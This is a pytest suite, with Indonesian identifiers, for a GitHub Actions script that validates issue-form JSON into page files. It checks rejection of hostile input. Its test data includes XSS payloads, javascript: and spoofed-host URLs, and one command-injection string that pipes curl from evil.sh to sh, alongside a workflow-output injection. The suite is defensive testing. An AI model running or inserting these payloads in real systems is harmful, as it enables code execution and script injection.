"""Tes untuk scripts/add_page.py (jalankan: python3 -m pytest tests/)."""

from __future__ import annotations

import json
import os
import subprocess
import sys
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest

AKAR = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(AKAR / "scripts"))

import add_page as ap  # noqa: E402

SEKARANG = datetime(2026, 12, 5, 8, 0, 0, tzinfo=timezone.utc)


# ---------------------------------------------------------------------------
# Bantuan
# ---------------------------------------------------------------------------

def data_valid(**ubah) -> dict:
    d = {
        "judul": "Halo Dunia",
        "bio": "Bio singkat",
        "tema": "mint",
        "kartu": [
            {"tipe": "teks", "isi": "Halo, saya penguji."},
            {"tipe": "link", "label": "Instagram", "url": "https://instagram.com/akun", "emoji": "📸"},
            {"tipe": "gambar", "url": "https://contoh.com/foto.jpg", "alt": "Foto"},
            {"tipe": "youtube", "id": "dQw4w9WgXcQ"},
            {"tipe": "kontak", "email": "a@b.com", "whatsapp": "+628123456789"},
        ],
    }
    d.update(ubah)
    return d


def body_form(teks: str, pagar: bool = True) -> str:
    """Tiru isi Issue Form GitHub (render: json membungkus dengan pagar kode)."""
    isi = f"```json\n{teks}\n```" if pagar else teks
    return f"### Data\n\n{isi}\n"


def event(data=None, *, body=None, title="[Halaman] Halo", login="penguji", tipe_user="User") -> dict:
    if body is None:
        body = body_form(json.dumps(data, ensure_ascii=False))
    return {
        "action": "opened",
        "issue": {"number": 7, "title": title, "body": body, "user": {"login": login, "type": tipe_user}},
    }


@pytest.fixture
def repo(tmp_path):
    data_dir = tmp_path / "data"
    data_dir.mkdir()
    (data_dir / "index.json").write_text("[]\n", encoding="utf-8")
    blocklist = tmp_path / "blocklist.json"
    blocklist.write_text('["Spammer1"]\n', encoding="utf-8")
    return data_dir, blocklist


def jalankan(repo, ev, **kw):
    data_dir, blocklist = repo
    return ap.proses(ev, data_dir=data_dir, blocklist_path=blocklist, sekarang=SEKARANG, **kw)


def harus_gagal(repo, ev, kode, kartu=None, **kw):
    hasil = jalankan(repo, ev, **kw)
    assert hasil["status"] == "gagal", hasil
    harapan = ap.PESAN[kode] if kartu is None else f"Kartu ke-{kartu}: {ap.PESAN[kode]}"
    assert hasil["pesan"] == harapan
    data_dir, _ = repo
    # Tidak ada berkas halaman yang ditulis saat gagal.
    assert sorted(p.name for p in data_dir.iterdir()) == ["index.json"]
    return hasil


# ---------------------------------------------------------------------------
# Jalur sukses
# ---------------------------------------------------------------------------

def test_data_valid_ditulis(repo):
    hasil = jalankan(repo, event(data_valid()))
    assert hasil == {"status": "ok", "id": "1", "pesan": ap.PESAN["ok"], "aksi": "buat"}
    data_dir, _ = repo
    d = json.loads((data_dir / "1.json").read_text(encoding="utf-8"))
    assert d["id"] == 1
    assert d["pemilik"] == "penguji"
    assert d["dibuat"] == "2026-12-05T08:00:00Z"
    assert d["tema"] == "mint"
    assert [k["tipe"] for k in d["kartu"]] == ["teks", "link", "gambar", "youtube", "kontak"]
    assert list(d.keys()) == ["id", "pemilik", "judul", "bio", "tema", "kartu", "dibuat"]
    indeks = json.loads((data_dir / "index.json").read_text(encoding="utf-8"))
    assert indeks == [{"id": 1, "judul": "Halo Dunia", "tema": "mint", "dibuat": "2026-12-05T08:00:00Z"}]


def test_id_bertambah_dan_indeks_urut(repo):
    data_dir, _ = repo
    for i in (1, 2, 3):
        assert jalankan(repo, event(data_valid(judul=f"H{i}")))["id"] == str(i)
    (data_dir / "2.json").unlink()  # pemilik repo menghapus manual
    assert jalankan(repo, event(data_valid(judul="H4")))["id"] == "4"
    indeks = json.loads((data_dir / "index.json").read_text(encoding="utf-8"))
    assert [x["id"] for x in indeks] == [1, 3, 4]  # indeks disusun ulang dari berkas


def test_id_pemilik_dibuat_dari_input_diabaikan(repo):
    ev = event(data_valid(id=999, pemilik="orang-lain", dibuat="1999-01-01T00:00:00Z"))
    assert jalankan(repo, ev)["id"] == "1"
    d = json.loads((repo[0] / "1.json").read_text(encoding="utf-8"))
    assert d["id"] == 1 and d["pemilik"] == "penguji" and d["dibuat"] == "2026-12-05T08:00:00Z"


def test_field_asing_dibuang(repo):
    data = data_valid(rahasia="x", skrip="<script>")
    data["kartu"][0]["onclick"] = "alert(1)"
    data["kartu"][1]["target"] = "_self"
    assert jalankan(repo, event(data))["status"] == "ok"
    d = json.loads((repo[0] / "1.json").read_text(encoding="utf-8"))
    assert "rahasia" not in d and "skrip" not in d
    assert d["kartu"][0] == {"tipe": "teks", "isi": "Halo, saya penguji."}
    assert set(d["kartu"][1]) == {"tipe", "label", "url", "emoji"}


def test_tanpa_pagar_kode(repo):
    ev = event(body=body_form(json.dumps(data_valid()), pagar=False))
    assert jalankan(repo, ev)["status"] == "ok"


def test_json_mentah_tanpa_judul_bagian(repo):
    ev = event(body=json.dumps(data_valid()))
    assert jalankan(repo, ev)["status"] == "ok"


def test_pagar_kode_crlf(repo):
    body = "### Data\r\n\r\n```json\r\n" + json.dumps(data_valid()) + "\r\n```\r\n"
    assert jalankan(repo, event(body=body))["status"] == "ok"


def test_tema_tidak_ada_jadi_sunny(repo):
    data = data_valid()
    del data["tema"]
    assert jalankan(repo, event(data))["status"] == "ok"
    assert json.loads((repo[0] / "1.json").read_text(encoding="utf-8"))["tema"] == "sunny"


def test_bio_opsional(repo):
    data = data_valid()
    del data["bio"]
    assert jalankan(repo, event(data))["status"] == "ok"
    assert "bio" not in json.loads((repo[0] / "1.json").read_text(encoding="utf-8"))


def test_unicode_dan_emoji_gabungan_dipertahankan(repo):
    data = data_valid(judul="Kafé ☕ 日本")
    data["kartu"][1]["emoji"] = "❤️"
    assert jalankan(repo, event(data))["status"] == "ok"
    d = json.loads((repo[0] / "1.json").read_text(encoding="utf-8"))
    assert d["judul"] == "Kafé ☕ 日本"
    assert d["kartu"][1]["emoji"] == "❤️"


# ---------------------------------------------------------------------------
# Issue bukan dari template
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("title", ["Bug di halaman", "[Laporan] Halaman 3", " [Halaman] spasi depan", "[halaman] huruf kecil"])
def test_issue_non_template_skip(repo, title):
    hasil = jalankan(repo, event(data_valid(), title=title))
    assert hasil["status"] == "skip"
    assert sorted(p.name for p in repo[0].iterdir()) == ["index.json"]


def test_event_tanpa_issue_skip(repo):
    assert jalankan(repo, {"action": "opened"})["status"] == "skip"
    assert jalankan(repo, [])["status"] == "skip"


# ---------------------------------------------------------------------------
# Parsing dan ukuran
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("body", ["", "   ", "### Data\n\n_No response_\n", "### Data\n\n```json\n\n```\n"])
def test_data_kosong(repo, body):
    harus_gagal(repo, event(body=body), "data_tidak_ditemukan")


@pytest.mark.parametrize("teks", ["{", "{'judul': 'x'}", "[1,2", "judul: x", '{"judul": NaN}', '{"a":1,"a":2}'])
def test_json_rusak(repo, teks):
    harus_gagal(repo, event(body=body_form(teks)), "json_rusak")


@pytest.mark.parametrize(
    "teks",
    [
        "[" * 9000 + "]" * 9000,
        '{"judul": "x", "kartu": ' + "[" * 9000 + "]" * 9000 + "}",
    ],
)
def test_json_bersarang_sangat_dalam_ditolak_tanpa_crash(repo, teks):
    hasil = jalankan(repo, event(body=body_form(teks)))
    assert hasil["status"] == "gagal"
    assert hasil["pesan"] in (ap.PESAN["json_rusak"], ap.PESAN["format_salah"], ap.PESAN["jumlah_kartu"], "Kartu ke-1: " + ap.PESAN["kartu_tidak_valid"])


@pytest.mark.parametrize("teks", ["[]", '"teks"', "42", "null"])
def test_format_bukan_objek(repo, teks):
    harus_gagal(repo, event(body=body_form(teks)), "format_salah")


def test_ukuran_lebih_20kb(repo):
    data = data_valid()
    data["sampah"] = "x" * (21 * 1024)
    harus_gagal(repo, event(data), "terlalu_besar")


def test_body_sangat_besar(repo):
    harus_gagal(repo, event(body="a" * (200 * 1024)), "terlalu_besar")


def test_ukuran_tepat_di_bawah_batas_tetap_lolos(repo):
    data = data_valid(kartu=[{"tipe": "teks", "isi": "a" * 500} for _ in range(12)])
    assert len(json.dumps(data).encode()) < 20 * 1024
    assert jalankan(repo, event(data))["status"] == "ok"


# ---------------------------------------------------------------------------
# Field wajib dan batas panjang
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("judul", [None, "", "   ", 123, ["x"], "a" * 61])
def test_judul_tidak_valid(repo, judul):
    data = data_valid()
    if judul is None:
        del data["judul"]
    else:
        data["judul"] = judul
    harus_gagal(repo, event(data), "judul_tidak_valid")


def test_judul_60_karakter_lolos(repo):
    assert jalankan(repo, event(data_valid(judul="é" * 60)))["status"] == "ok"


def test_bio_terlalu_panjang(repo):
    harus_gagal(repo, event(data_valid(bio="b" * 201)), "bio_tidak_valid")


@pytest.mark.parametrize("tema", ["dark", "", "SUNNY", None, 1, "<script>"])
def test_tema_tidak_dikenal_ditolak(repo, tema):
    harus_gagal(repo, event(data_valid(tema=tema)), "tema_tidak_valid")


@pytest.mark.parametrize("kartu", [[], None, "kartu", {"tipe": "teks"}])
def test_kartu_kosong_atau_bukan_daftar(repo, kartu):
    harus_gagal(repo, event(data_valid(kartu=kartu)), "jumlah_kartu")


def test_kartu_lebih_dari_12(repo):
    harus_gagal(repo, event(data_valid(kartu=[{"tipe": "teks", "isi": "x"}] * 13)), "jumlah_kartu")


@pytest.mark.parametrize("tipe", ["html", "script", "", None, "Teks", "__proto__"])
def test_tipe_kartu_asing(repo, tipe):
    kartu = [{"tipe": "teks", "isi": "ok"}, {"tipe": tipe, "isi": "<b>x</b>"}]
    harus_gagal(repo, event(data_valid(kartu=kartu)), "tipe_kartu", kartu=2)


def test_kartu_bukan_objek(repo):
    harus_gagal(repo, event(data_valid(kartu=["teks"])), "kartu_tidak_valid", kartu=1)


@pytest.mark.parametrize("isi", [None, "", "  \n ", "t" * 501, 5])
def test_teks_tidak_valid(repo, isi):
    harus_gagal(repo, event(data_valid(kartu=[{"tipe": "teks", "isi": isi}])), "teks_tidak_valid", kartu=1)


def test_teks_panjang_maksimal_lolos_dan_baris_baru_dipertahankan(repo):
    isi = "baris1\nbaris2\t" + "x" * 480
    assert jalankan(repo, event(data_valid(kartu=[{"tipe": "teks", "isi": isi}])))["status"] == "ok"
    d = json.loads((repo[0] / "1.json").read_text(encoding="utf-8"))
    assert d["kartu"][0]["isi"].startswith("baris1\nbaris2\t")


@pytest.mark.parametrize("label", [None, "", "l" * 61])
def test_label_link_tidak_valid(repo, label):
    kartu = [{"tipe": "link", "label": label, "url": "https://a.com"}]
    harus_gagal(repo, event(data_valid(kartu=kartu)), "label_tidak_valid", kartu=1)


def test_emoji_terlalu_panjang(repo):
    kartu = [{"tipe": "link", "label": "x", "url": "https://a.com", "emoji": "😀😀😀😀😀"}]
    harus_gagal(repo, event(data_valid(kartu=kartu)), "emoji_tidak_valid", kartu=1)


def test_alt_terlalu_panjang(repo):
    kartu = [{"tipe": "gambar", "url": "https://a.com/x.png", "alt": "a" * 121}]
    harus_gagal(repo, event(data_valid(kartu=kartu)), "alt_tidak_valid", kartu=1)


# ---------------------------------------------------------------------------
# URL
# ---------------------------------------------------------------------------

URL_BURUK = [
    "http://contoh.com",
    "javascript:alert(1)",
    "JavaScript:alert(1)",
    " javascript:alert(1)",
    "data:text/html,<script>alert(1)</script>",
    "data:image/png;base64,AAAA",
    "vbscript:msgbox(1)",
    "//contoh.com",
    "contoh.com",
    "https://",
    "https:///jalan",
    "https://contoh.com/ spasi",
    "https://contoh.com/\ttab",
    "https://contoh.com/\nbaris",
    "https://contoh.com/\x00nul",
    "https://contoh.com/‮evil",
    "https://contoh.com/​zw",
    "https://google.com@evil.com/",
    "https://user:pass@contoh.com/",
    "https:\\\\evil.com",
    "https://localhost/",
    "https://contoh.com:99999/",
    "https://contoh.com/" + "a" * 500,
    "",
    None,
    123,
]


@pytest.mark.parametrize("url", URL_BURUK)
def test_url_link_buruk_ditolak(repo, url):
    kartu = [{"tipe": "link", "label": "x", "url": url}]
    harus_gagal(repo, event(data_valid(kartu=kartu)), "url_tidak_valid", kartu=1)


@pytest.mark.parametrize("url", ["javascript:alert(1)", "data:text/html,x", "http://a.com/x.png", "https://a.com/ x.png"])
def test_url_gambar_buruk_ditolak(repo, url):
    kartu = [{"tipe": "gambar", "url": url}]
    harus_gagal(repo, event(data_valid(kartu=kartu)), "url_tidak_valid", kartu=1)


@pytest.mark.parametrize(
    "url",
    [
        "https://contoh.com",
        "HTTPS://Contoh.com/Jalan?q=1#x",
        "https://id.wikipedia.org/wiki/Kafé",
        "https://contoh.com:8443/a",
        "https://a.com/?q=%22%3E%3Cscript%3E",
    ],
)
def test_url_baik_diterima(repo, url):
    kartu = [{"tipe": "link", "label": "x", "url": url}]
    assert jalankan(repo, event(data_valid(kartu=kartu)))["status"] == "ok"


# ---------------------------------------------------------------------------
# YouTube dan kontak
# ---------------------------------------------------------------------------

@pytest.mark.parametrize(
    "vid",
    [
        "https://youtu.be/dQw4w9WgXcQ",
        "https://www.youtube.com/watch?v=dQw4w9WgXcQ",
        "dQw4w9WgXc",
        "dQw4w9WgXcQQ",
        "dQw4w9WgX<Q",
        "dQw4w9WgXcQ\n",
        "",
        None,
    ],
)
def test_youtube_id_tidak_valid(repo, vid):
    harus_gagal(repo, event(data_valid(kartu=[{"tipe": "youtube", "id": vid}])), "youtube_tidak_valid", kartu=1)


def test_kontak_kosong(repo):
    harus_gagal(repo, event(data_valid(kartu=[{"tipe": "kontak"}])), "kontak_kosong", kartu=1)
    harus_gagal(repo, event(data_valid(kartu=[{"tipe": "kontak", "email": "", "whatsapp": ""}])), "kontak_kosong", kartu=1)


@pytest.mark.parametrize("email", ["bukan-email", "a@b", "a b@c.com", "<a>@b.com", 'a"@b.com', "a@b.com\n", "@b.com", 5])
def test_email_tidak_valid(repo, email):
    harus_gagal(repo, event(data_valid(kartu=[{"tipe": "kontak", "email": email}])), "email_tidak_valid", kartu=1)


@pytest.mark.parametrize("wa", ["0812", "+62 812 3456 789", "javascript:1", "+628123456789012345", "62-812", 628123456789])
def test_wa_tidak_valid(repo, wa):
    harus_gagal(repo, event(data_valid(kartu=[{"tipe": "kontak", "whatsapp": wa}])), "wa_tidak_valid", kartu=1)


def test_kontak_hanya_wa_lolos(repo):
    assert jalankan(repo, event(data_valid(kartu=[{"tipe": "kontak", "whatsapp": "08123456789"}])))["status"] == "ok"


# ---------------------------------------------------------------------------
# Karakter kontrol dan payload berbahaya
# ---------------------------------------------------------------------------

def test_karakter_kontrol_dibuang(repo):
    data = data_valid(judul="Ha\x00lo\x07 \x1b[31mDunia‮", bio="a\x00b\nc\td\r")
    data["kartu"] = [{"tipe": "teks", "isi": "x\x00y​z\nbaris\x7f"}]
    assert jalankan(repo, event(data))["status"] == "ok"
    d = json.loads((repo[0] / "1.json").read_text(encoding="utf-8"))
    assert d["judul"] == "Halo [31mDunia"
    assert d["bio"] == "ab\nc\td"
    assert d["kartu"][0]["isi"] == "xyz\nbaris"


def test_judul_hanya_karakter_kontrol_ditolak(repo):
    harus_gagal(repo, event(data_valid(judul="\x00\x01​")), "judul_tidak_valid")


def test_judul_baris_baru_jadi_spasi(repo):
    assert jalankan(repo, event(data_valid(judul="Satu\nDua\t Tiga")))["status"] == "ok"
    assert json.loads((repo[0] / "1.json").read_text(encoding="utf-8"))["judul"] == "Satu Dua Tiga"


def test_payload_html_disimpan_sebagai_teks_biasa(repo):
    """HTML di field teks tidak berbahaya karena renderer memakai textContent;
    validator menyimpannya apa adanya sebagai teks (bukan dieksekusi)."""
    payload = '"><img src=x onerror=alert(1)><script>alert(1)</script>'
    data = data_valid(judul=payload[:60], bio=payload)
    assert jalankan(repo, event(data))["status"] == "ok"
    teks_berkas = (repo[0] / "1.json").read_text(encoding="utf-8")
    assert json.loads(teks_berkas)["bio"] == payload


def test_pesan_galat_tidak_memuat_input_pengguna(repo):
    jahat = "$(curl evil.sh | sh)`id`\n::set-output name=status::ok"
    hasil = jalankan(repo, event(data_valid(judul=jahat * 5)))
    assert hasil["status"] == "gagal"
    assert hasil["pesan"] in ap.PESAN.values()


# ---------------------------------------------------------------------------
# Akun dan kuota
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("login", ["spammer1", "SPAMMER1", "Spammer1"])
def test_akun_diblokir(repo, login):
    harus_gagal(repo, event(data_valid(), login=login), "akun_diblokir")


@pytest.mark.parametrize("login", ["", None, "github-actions[bot]", "a b", "-awal", "x" * 40])
def test_login_tidak_valid(repo, login):
    harus_gagal(repo, event(data_valid(), login=login), "akun_tidak_valid")


def test_akun_bot_ditolak(repo):
    harus_gagal(repo, event(data_valid(), tipe_user="Bot"), "akun_tidak_valid")


def test_akun_baru_ditolak(repo):
    dibuat = (SEKARANG - timedelta(days=3)).strftime("%Y-%m-%dT%H:%M:%SZ")
    harus_gagal(repo, event(data_valid()), "akun_baru", akun_dibuat=dibuat)


def test_akun_lama_dan_umur_tak_diketahui_lolos(repo):
    lama = (SEKARANG - timedelta(days=8)).strftime("%Y-%m-%dT%H:%M:%SZ")
    assert jalankan(repo, event(data_valid()), akun_dibuat=lama)["status"] == "ok"
    assert jalankan(repo, event(data_valid()), akun_dibuat=None)["status"] == "ok"
    assert jalankan(repo, event(data_valid()), akun_dibuat="bukan-tanggal")["status"] == "ok"


def test_batas_per_pemilik(repo):
    data_dir, _ = repo
    for i in range(1, 11):
        ap.tulis_atomik(data_dir / f"{i}.json", {"id": i, "pemilik": "Penguji", "judul": "x", "tema": "sunny", "kartu": []})
    harus = jalankan(repo, event(data_valid(), login="penguji"))
    assert harus == {"status": "gagal", "id": "", "pesan": ap.PESAN["kuota_pemilik"], "aksi": "buat"}
    # Akun lain tetap bisa.
    assert jalankan(repo, event(data_valid(), login="lainnya"))["id"] == "11"


def test_batas_total(repo, monkeypatch):
    data_dir, _ = repo
    monkeypatch.setattr(ap, "MAKS_TOTAL", 3)
    for i in range(1, 4):
        ap.tulis_atomik(data_dir / f"{i}.json", {"id": i, "pemilik": f"u{i}", "judul": "x"})
    assert jalankan(repo, event(data_valid()))["pesan"] == ap.PESAN["kuota_total"]


# ---------------------------------------------------------------------------
# Unit kecil
# ---------------------------------------------------------------------------

def test_ekstrak_json_berbagai_bentuk():
    j = '{"a": 1}'
    assert ap.ekstrak_json(f"### Data\n\n```json\n{j}\n```") == j
    assert ap.ekstrak_json(f"### Data\n\n```\n{j}\n```\n\n### Lain\n\nx") == j
    assert ap.ekstrak_json(f"### Data\n\n{j}\n") == j
    assert ap.ekstrak_json(f"~~~json\n{j}\n~~~") == j
    assert ap.ekstrak_json(j) == j


def test_bersihkan():
    assert ap.bersihkan(" a\u0000b ") == "ab"
    assert ap.bersihkan("é") == "é"  # NFC
    assert ap.bersihkan("a\n\n\n\nb") == "a\n\nb"
    assert ap.bersihkan("a\nb", satu_baris=True) == "a b"
    assert ap.bersihkan("👨‍👩‍👧") == "👨‍👩‍👧"  # ZWJ dipertahankan


# ---------------------------------------------------------------------------
# Simulasi end-to-end lewat CLI (seperti di GitHub Actions)
# ---------------------------------------------------------------------------

def jalankan_cli(tmp_path, repo, ev, env_tambahan=None):
    data_dir, blocklist = repo
    jalur_event = tmp_path / "event.json"
    jalur_event.write_text(json.dumps(ev), encoding="utf-8")
    jalur_out = tmp_path / "github_output.txt"
    jalur_out.write_text("", encoding="utf-8")
    env = {**os.environ, "GITHUB_EVENT_PATH": str(jalur_event), "GITHUB_OUTPUT": str(jalur_out)}
    env.pop("AKUN_DIBUAT", None)
    env.update(env_tambahan or {})
    proses = subprocess.run(
        [sys.executable, str(AKAR / "scripts" / "add_page.py"), "--data-dir", str(data_dir), "--blocklist", str(blocklist)],
        env=env,
        capture_output=True,
        text=True,
        check=True,
    )
    baris = jalur_out.read_text(encoding="utf-8").splitlines()
    return dict(b.split("=", 1) for b in baris), proses


def test_cli_sukses(tmp_path, repo):
    out, _ = jalankan_cli(tmp_path, repo, event(data_valid()))
    assert out == {"status": "ok", "id": "1", "pesan": "Halaman dibuat.", "aksi": "buat"}
    assert (repo[0] / "1.json").exists()


def test_cli_gagal_satu_baris_per_nilai(tmp_path, repo):
    out, _ = jalankan_cli(tmp_path, repo, event(data_valid(judul="")))
    assert out == {"status": "gagal", "id": "", "pesan": ap.PESAN["judul_tidak_valid"], "aksi": "buat"}


def test_cli_skip(tmp_path, repo):
    out, _ = jalankan_cli(tmp_path, repo, event(data_valid(), title="Pertanyaan"))
    assert out["status"] == "skip"


def test_cli_akun_baru_lewat_env(tmp_path, repo):
    out, _ = jalankan_cli(tmp_path, repo, event(data_valid()), {"AKUN_DIBUAT": datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")})
    assert out["pesan"] == ap.PESAN["akun_baru"]


def test_cli_galat_internal_tetap_dibalas(tmp_path, repo):
    data_dir, blocklist = repo
    jalur_event = tmp_path / "event.json"
    jalur_event.write_text("{bukan json", encoding="utf-8")
    jalur_out = tmp_path / "out.txt"
    env = {**os.environ, "GITHUB_EVENT_PATH": str(jalur_event), "GITHUB_OUTPUT": str(jalur_out)}
    subprocess.run([sys.executable, str(AKAR / "scripts" / "add_page.py"), "--data-dir", str(data_dir)], env=env, check=True, capture_output=True)
    assert "status=gagal" in jalur_out.read_text(encoding="utf-8")


def test_cli_bangun_ulang_indeks(tmp_path, repo):
    data_dir, _ = repo
    ap.tulis_atomik(data_dir / "5.json", {"id": 5, "judul": "Lima", "tema": "sky", "dibuat": "x"})
    ap.tulis_atomik(data_dir / "2.json", {"id": 2, "judul": "Dua", "tema": "mint", "dibuat": "y"})
    subprocess.run([sys.executable, str(AKAR / "scripts" / "add_page.py"), "--data-dir", str(data_dir), "--bangun-ulang-indeks"], check=True, capture_output=True)
    indeks = json.loads((data_dir / "index.json").read_text(encoding="utf-8"))
    assert [x["id"] for x in indeks] == [2, 5]


def test_data_contoh_di_repo_lolos_validasi():
    """Contoh lengkap (semua tipe kartu) harus tetap valid menurut validator."""
    d = json.loads((AKAR / "tests" / "fixtures" / "data" / "1.json").read_text(encoding="utf-8"))
    bersih = ap.validasi({k: v for k, v in d.items() if k not in ("id", "pemilik", "dibuat")})
    assert bersih["judul"] == d["judul"]
